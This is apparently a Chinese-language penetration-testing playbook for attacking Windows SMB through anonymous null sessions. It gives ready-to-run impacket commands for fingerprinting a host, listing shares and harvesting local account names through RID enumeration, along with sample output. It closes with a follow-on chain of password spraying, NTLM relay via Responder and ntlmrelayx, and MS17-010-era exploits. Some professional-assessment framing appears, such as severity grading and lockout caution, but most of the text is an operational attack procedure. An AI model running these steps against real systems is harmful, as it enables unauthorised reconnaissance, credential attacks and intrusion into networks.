# SMB 匿名空会话 → 共享枚举 + LSA/RID 账号枚举

## 0. 前置条件

- 目标 `445/tcp` 可达：`nc -vz <TARGET_IP> 445`
- 无需任何账号/口令/哈希/票据
- 本机 impacket（实测 0.13.1）+ Python3
- 有系统代理时确保 SMB 直连不被代理拦截（必要时经隧道把 445 转发到 `127.0.0.1:445`）

## 1. 一步定性：指纹 + Null Session 判定

```bash
DumpNTLMInfo.py <TARGET_IP>
```

真实回显（Windows Server 2008 R2 实例）：

```
[+] SMBv1 Enabled : True
[+] Prefered Dialect: SMB 2.1
[+] Server Security : SIGNING_ENABLED (not required)
[+] Name : MTA01
[+] OS : Windows NT 6.1 Build 7601
[+] Null Session : True
```

判据：
- `Null Session : True` → 空会话可用，继续
- `Null Session : False` → 本条不成立（Win2012+ 默认 `RestrictAnonymous=1`），转凭据/PtH 路线
- `SIGNING_ENABLED (not required)` → 可评估 NTLM relay / PtH
- 同时拿到 `Name`（NetBIOS 名）、`OS` build（用于 Nday 匹配）

## 2. 匿名枚举共享（srvsvc）

```bash
printf 'shares\n' | smbclient.py -no-pass -target-ip <TARGET_IP> guest@<NETBIOS_NAME>
```

回显：

```
ADMIN$   DISK   (SPECIAL) Remote Admin
C$       DISK   (SPECIAL) Default share
D$       DISK   (SPECIAL) Default share
E$       DISK   (SPECIAL) Default share
F$       DISK   (SPECIAL) Default share
IPC$     IPC    (SPECIAL) Remote IPC
```

要点：**能列出 ≠ 能进入**。管理共享名本身只是资产结构信息。

## 3. 匿名 LSA / RID 枚举（lsarpc）

```bash
lookupsid.py -no-pass -target-ip <TARGET_IP> 'guest@<NETBIOS_NAME>'
```

回显：

```
Domain SID is: S-1-5-21-4058256014-2065487229-1663294483
500: <HOST>\Administrator (SidTypeUser)
501: <HOST>\Guest (SidTypeUser)
1009: <HOST>\administrador (SidTypeUser)
```

要点：
- 域/机器 SID 到手 → 可推导任意 RID 对应 SID，做 SID 喷洒
- 500/501/1009 等为**确证存在**的本地账号名，直接作为口令喷洒/密码策略探测的用户名单
- 非英文本地化账号名（如 `administrador`）常被默认词表漏掉，价值高

## 4. 阴性对照（必做，决定定性与严重度）

```bash
# 4.1 空会话能否真正进入管理共享
printf 'use C$\nls\n' | smbclient.py -no-pass -target-ip <TARGET_IP> guest@<NETBIOS_NAME>
# → SMB SessionError: code: 0xc0000022 - STATUS_ACCESS_DENIED

# 4.2 枚举出的账号 + 猜测口令能否登录（1~2 发即停，避免锁户）
printf 'use C$\nls\n' | smbclient.py -target-ip <TARGET_IP> 'Administrator:<REDACTED>@<NETBIOS_NAME>'
# → SMB SessionError: code: 0xc000006d - STATUS_LOGON_FAILURE
```

结论写法：**匿名空会话仅能枚举（共享名 / 账号名 / 主机指纹），不能读取共享内容**；严重度按信息泄露定（medium），不要写成未授权文件读取。

## 5. 后续利用链

| 拿到的东西 | 下一步 |
|---|---|
| 本地账号名 + RID | 口令喷洒（spray 前先测锁定策略）、AS-REP/Kerberos 枚举 |
| `SIGNING_ENABLED (not required)` | NTLM relay（Responder + ntlmrelayx）、SMB relay 到其它主机 |
| OS build / SMBv1 启用 | 匹配同代 Nday（MS17-010 等），但要确认补丁级别再打 |
| 共享清单（含非默认共享） | 用任意低权/服务账号定向读 |

## 6. 失败排查

- `Null Session : False` → 目标已加固，放弃本条
- 连接超时 / reset → 445 被过滤，或走了代理；改直连或隧道
- `STATUS_INVALID_PARAMETER` / 名字解析失败 → host 段用 `guest@<TARGET_IP>` 兜底
- 列出为空列表 → 空会话可协商但 srvsvc 被策略限制，仍可用 lookupsid 单独试